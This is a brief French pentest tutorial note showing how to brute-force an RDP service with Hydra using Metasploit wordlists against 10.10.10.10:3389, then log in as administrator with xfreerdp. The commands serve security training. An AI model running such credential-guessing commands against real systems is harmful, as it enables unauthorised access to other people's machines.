---
icon: desktop
---

# RDP - Attaque par force brute

Pour effectuer un **brute force** sur un service RDP, nous utilisons **Hydra** pour tester un grand nombre de combinaisons d'utilisateurs et de mots de passe.

Exemple d'attaque brute force RDP avec Hydra :

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/commmon_users.txt -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt rdp://10.10.10.10 -s 3389
```

<figure><img src="../../.gitbook/assets/{39510357-5475-4D9A-A71A-D540962E45C3}.png" alt=""><figcaption></figcaption></figure>

* Cette commande tente de se connecter à l'adresse `10.10.10.10` via le port `3389` (RDP).
* Pour se connecter à un serveur RDP avec des informations valides, on peut utiliser **xfreerdp** :

```bash
xfreerdp /u:administrator /p:qwertyuiop /v:10.10.10.10:3389
```
